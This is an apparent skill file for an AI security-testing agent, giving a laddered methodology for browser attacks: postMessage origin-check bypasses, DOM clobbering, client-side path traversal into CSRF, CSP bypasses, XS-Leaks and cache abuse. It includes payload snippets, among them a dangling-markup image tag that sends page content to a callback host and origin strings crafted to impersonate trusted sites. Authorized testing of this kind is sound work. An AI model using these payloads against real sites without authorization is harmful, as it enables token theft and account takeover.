---
name: browser-security
description: Browser trust boundaries - postMessage/iframe origins, DOM clobbering, client-side path traversal, dangling markup, CSP reality, XS-Leaks
class: browser_security
class_registry: false
tier: methodology
display_name: Browser Security & DOM Testing (agent-browser Operation)
---
# Browser Security & DOM Testing

Use this skill when exploitability depends on browser behavior beyond a basic HTML injection: origins, browsing contexts, window/frame ownership, router decoding, CSP, caches, and user activation. Pair with `xss`, `oauth`, `open_redirect`, `csrf`, or `semantic_confusion` when one of those is the primary class; load `electron_desktop_apps` for Electron renderers with preload/IPC bridges. For an agent test: controlled browser profile in the sandbox, synthetic accounts, target allowlist, redact tokens and message contents from captures, restore monkey-patched APIs and unregister test workers after validation. Never attempt to spoof browser-generated `event.origin` — vary the sender URL instead and record the serialized origin the browser supplies.

## When this applies

- A response contains `addEventListener("message", ...)` listeners, or the page runs inside/next to an iframe, popup, or opener relationship you can influence (`window.open` targets, named frames).
- HTML injection is possible but `<script>` is blocked (CSP nonce/hash, sanitizer) — markup-only injection still pays through DOM clobbering and dangling markup.
- A frontend framework routes (`useParams`, `useSearchParams`, `location.hash`, `location.pathname`) interpolate into `fetch()`/XHR URLs.
- CSP, COOP/COEP/CORP, or `X-Frame-Options` are present — their per-route differences are attack surface, not just a defense.
- Service workers, Cache API, or IndexedDB are in play, or constrained script executes in a worker/Blob context.
- Exploitability hinges on browser state: window names, history, activation, navigation type — not server logic alone.

## Mature-program reality

Fixed on hardened targets: postMessage handlers with no origin check on obvious endpoints, classic `innerHTML` DOM XSS, `javascript:` URL navigation, naive `window.open` sinks.

Still breaking 2024-2026:

- **Origin checks written as string operations** (`startsWith`, `indexOf`, regex over the serialized origin) instead of URL-parse-then-compare. Bypassed with sibling domains (`trusted.example.attacker.com`), userinfo (`https://trusted.example@attacker.com`), and redirect-chained senders. Most apps never fixed the parsing, only added the check.
- **Sender trust tied to contestable identifiers**: `event.source === someWindow` or opener references where the attacker can win the window-name race, reuse a named frame, or inherit the reference through a blocked intermediate frame.
- **DOM clobbering surviving sanitizers**: markup-only injection overriding `window.config`, form-control `name` collisions, anchor `id`/`name` pairs the app later reads as URLs or objects.
- **Client-side path traversal (CSPT)**: framework-decoded router params concatenated into authenticated fetch paths. The browser's own origin attaches cookies and CSRF tokens automatically, so CSPT converts into authenticated state change from the trusted origin (CSPT2CSRF) with zero cross-site content — usually the highest-value escalation on mature programs.
- **Dangling markup** where CSP blocks script but allows attacker-controlled markup: unclosed attribute/img exfiltrating adjacent page HTML (tokens in forms, meta tags) to a callback host.
- **Real but brittle CSP**: nonce disclosed in scriptless-reflected positions, `strict-dynamic` with allowlisted gadget hosts (CDN JS with eval-adjacent gadgets), missing `base-uri`, per-route policy drift on error/API/static/callback paths.
- **XS-Leaks that survived**: frame-count, load/error-event, and timing oracles against endpoints that did not adopt COOP/CORP uniformly.
- Chrome Local Network Access is permission-gated and split (`local-network` vs loopback); a working server-side SSRF does not establish browser-to-LAN reachability. Verify permission state before claiming it; treat as a niche branch, not a default.

## Fingerprint first

Two harmless observations decide the branch:

1. **Header/policy map**: capture the exact target page (not a sibling route) with `view_request` / `list_requests`. Record CSP directives, framing headers, cookie SameSite, and whether the route is client-rendered. Nonce-based CSP → gadget/nonce-leak branch; `unsafe-inline`/wildcards → direct injection branch; weaker policy on error/API/static/callback routes → drift branch (often the only hole).
2. **Pre-navigation runtime instrumentation**: post-load hooks miss boot-time listeners. Run CDP instrumentation *before* app JS (`metis-dom-tracer "https://target/app?id=<canary>" --canary <canary>` in the sandbox, or an init script that hooks `window.addEventListener`/`fetch` and restores after): enumerate `message` listeners via `DOMDebugger.getEventListeners(window)`, probe `MessageEvent.prototype.data` with a recursive ES6 Proxy to reveal which properties minified handlers read, and log CSPT fetch/XHR path interpolations. A handler that reads `data.action` before any origin decision, or compares origin with a regex, is the primary target. No listeners and no router-param fetch sinks → drop to the XS-Leak/cache branches.

Also grep harvested sources: `harvest_source_maps` output lands under `/workspace/.metis/sourcemaps/<host>/`; search with `rg` for `postMessage`, `window.open`, named targets, `useParams`/`useSearchParams` flowing into `fetch`, `dangerouslySetInnerHTML`/`v-html`/`bypassSecurityTrust*`, service-worker registration, Cache API writes, Blob URLs, dynamic `import()`, and `document.currentScript` gadget loaders. Cross-check CSP across document/API/error/redirect routes with `extract_endpoints_from_js` for route definitions.

## Test ladder

Ordered cheapest-first. Every probe is benign unless marked.

### Rung 1 — postMessage origin-check quality

**Probe**: from a controlled origin, post a schema-shaped message (`win.postMessage(JSON.stringify({action:"x", ...}), "*")`, then with the exact trusted origin string). **Oracle**: the listener reacts — navigation, DOM update, credentialed fetch, state change. **Proves**: handler reachable cross-origin; map its reachable action set next.

Then attack the check itself, cheapest variants first: subdomain suffix (`trusted.example.attacker.com`), userinfo (`https://trusted.example@attacker.com`), fragment/path masquerade, and a trusted-origin URL that 302s to you. **Oracle**: any variant accepted. **Proves**: string-based origin comparison — file with that exact variant.

### Rung 2 — sender trust (source checks)

**Probe**: when the handler checks `event.source === trustedWindow` or an opener reference, open the target from your page with a matching `window` name, or embed it as an iframe named after a predictable app frame. **Oracle**: message accepted from your context. **Proves**: trust bound to a name/reference you can contest, not to an origin. Random per-flow names, `noopener`, or COOP isolation kill this branch.

### Rung 3 — DOM clobbering

**Probe**: inject markup-only payloads where sanitizer/CSP allows elements: `<a id=config>`, `<a id=config name=url href=...>`, `<form><input name=action value=...>`, nested `<img name=...>` pairs for object paths (`<a id=x><a id=x name=y>` → `window.x.y`), plus `id`/`name` colliding with app globals the page reads (`window.config`, `window.renderer`). **Oracle**: load the page without injection and show the global is undefined/different; with injection, show the app consumed your value (URL fetched, branch taken). **Proves**: HTML-only injection reaches a JS-decided sink. Only a finding when the clobbered value flows to `src`/`href`/navigation/`Function`-adjacent code.

### Rung 4 — client-side path traversal (CSPT)

**Probe**: in the sandbox browser, capture the **final wire URL** (not the input string) for router params fed into fetch: `/profile/%2f%2e%2e%2fadmin`, `/profile/..%2fadmin`, `#/settings/../../x`, query variants. **Oracle**: the request on the proxy differs from the app-visible route, or the API returns a different resource; a paired sibling path without the traversal shows the decode is param-controlled. **Proves**: CSPT source→sink. Record with `record_primitive(primitive_type="cspt_sink", value="fetch('/api/user/'+id)", source_surface=<route>, description=...)`, then run `synthesize_attack_chains()` for the CSPT→CSRF direction: the request originates from the app's own origin, so CSRF tokens and SameSite cookies ride along — it defeats token defenses and SameSite in one move.

### Rung 5 — dangling markup

**Probe**: when script is blocked but raw markup lands, inject an unclosed tag spanning the next chunk of victim HTML: `<img src="//callback-host/x?leak=`. Configure with `configure_callback_endpoint` and a unique per-test label; run `check_callback_hits` afterwards. **Oracle**: a hit whose path contains page content up to the next quote (form tokens, meta tags, emails rendered after the injection point). **Proves**: scriptless cross-origin exfiltration. Dead on pages where nothing sensitive renders after injection, or if a CSP `img-src` blocks the callback host.

### Rung 6 — CSP reality check

**Probe**: collect CSP on every response class. Test the ranked bypasses: (a) is the nonce reflected in any attacker-influenced position (search the response for the nonce in content you control — a scriptless reflection still leaks it)? (b) allowlisted gadget hosts (`*.google.com`, cdnjs, `*.cloudfront.net` JSONP/eval gadgets)? (c) missing `base-uri` with injectable `<base>`? (d) `strict-dynamic` with a controllable `document.currentScript` loader? (e) `frame-ancestors`/policy drift on error routes? **Oracle**: a reflected nonce **plus** one controllable script sink, or a gadget host reachable through an existing injection. **Proves**: CSP bypass only when the second sink exists — a nonce leak or missing `base-uri` alone is not a finding.

### Rung 7 — XS-Leak oracles (only when rungs 1-6 are dry)

**Probe**: frame a status-differentiating endpoint and count `window.frames.length`, or compare load/error events and response timing across two resource states (exists vs missing, authorized vs not) in ≥20 paired randomized trials; use `verify_timing_differential` for the timing class. **Oracle**: statistically separated outcomes with a noise baseline, stable across networks. **Proves**: cross-origin state inference about a resource the attacker cannot read. COOP+CORP+cache partitioning deployed everywhere kills this branch — verify before writing anything.

### Rung 8 — workers and caches

**Probe**: when constrained script executes (worker, Blob URL), inventory capabilities instead of dismissing impact: credentialed same-origin `fetch`, `postMessage` gadgets into the main page, shared Cache API/IndexedDB writes. **Oracle**: a later main-thread context or session consumes the value you wrote. **Proves**: persistence/exfil. Service-worker scope hijack is high impact but requires proving registration scope, controller acquisition, and update survivability; compare a direct subresource request with the same request proxied through the SW fetch handler (destination/mode can differ).

**Stop rules**: listener parses origin as a URL, matches exact origin + schema + source → postMessage branch dead. Router param never reaches a URL sink on the wire → CSPT dead. CSP intact on every response class, no gadget host, no nonce reflection → CSP branch dead; do not brute-force bypass lists.

## Verification discipline

- Every postMessage claim needs paired controls: identical message from the trusted origin (must succeed) and from your origin (observed behavior), plus the origin-string variant that was rejected — proving the check exists but is bypassable. Use `verify_boolean_differential` on handler side effects (state change present/absent), not console output.
- Clobbering: two loads — without injection the global is undefined/different, with injection the app consumes your value. A name collision nothing reads is a dead end.
- CSPT: capture the browser-parsed final request via the proxy; pair with a benign sibling path that does not traverse. State-changing impact is proven by reading the changed state back, not by the fetch firing.
- Dangling markup / XS-Leaks: `configure_callback_endpoint` + unique canary labels (`verify_canary_or_math` for timing separation); a callback hit carrying only your own label is a false positive. Quantify leak separation with a noise baseline; a single hit is not an oracle.
- Record the interaction requirement precisely: click, drag, popup permission, login state, timing window. Never claim zero-click when a gesture is needed.
- Cross-browser scope: name Chromium/Firefox/Safari applicability for browser-specific primitives and retest; these behaviors change faster than server-side ones.

## Evidence to file

- Browsing-context graph at exploit time: origins, opener/parent/child relations, names, COOP/COEP/CORP/CSP of each context, browser family/version.
- postMessage: browser-supplied serialized `event.origin` and `event.source` (attacker-supplied strings are not evidence), full `event.data`, resulting privileged action, and the rejected-control variant.
- CSPT: source route URL → final wire request URL (proxy capture ID) → security-relevant response or state change.
- Clobbering: DOM snapshot with injected nodes + the app's subsequent consumption.
- Dangling markup: injection response + callback hit log with leaked content prefix.
- XS-Leaks: trial table (n, outcomes per state) + timing distribution.
- The validator re-runs the probe pair (benign control + exploit variant) in a fresh browser profile.

## Dead ends

- `alert()`-only DOM XSS; postMessage that reaches a listener but fails schema/state validation before any privileged action.
- Spoofing `event.origin` — the browser generates it; vary the sender URL instead.
- XS-Leaks against apps with COOP+CORP+cache partitioning uniformly deployed; pre-2023 catalogs (history-length variants, cache timing on partitioned caches).
- Named-window hijack where names are randomized per flow, `noopener` is set, or COOP isolates the group.
- "Worker executes" with no sensitive API, shared state, or main-thread gadget reachable.
- CSP nonce disclosure with no controllable sink to reuse it; brute-forcing bypass lists against modern `strict-dynamic`+nonce deployments without a gadget host.
- Browser LNA claims without verifying permission/flag state; oversized-URL/header/cookie inflation and redirect-loop tests without a restartable lab and strict ceilings.

## Chain opportunities

- `cspt_sink` → CSPT2CSRF: authenticated state change (email/role change) from the app's own origin — pair with the `csrf` skill and `synthesize_attack_chains()`.
- `postmessage_handler` (weak origin/source check) → XSS if a reachable action renders attacker data; forced actions or same-origin SSRF if it drives fetch/navigation.
- `dom_clobbering` → DOM XSS when the clobbered value flows to a script/URL sink; config injection for behavior hijack.
- `dangling_markup_callback` → token/secret exfiltration; chain with forced flows for full account capture.
- `csp_nonce_leak` + one reflected script sink → full XSS on a nonce-protected page.
- `cache_poisoning` (worker/Cache API write) → stored XSS or credential capture for later sessions.
- XS-Leak oracle → resource-existence inference → enumeration primitive chained into `shadow_api` / IDOR surfaces via `synthesize_attack_chains()` and `execute_attack_chain`.
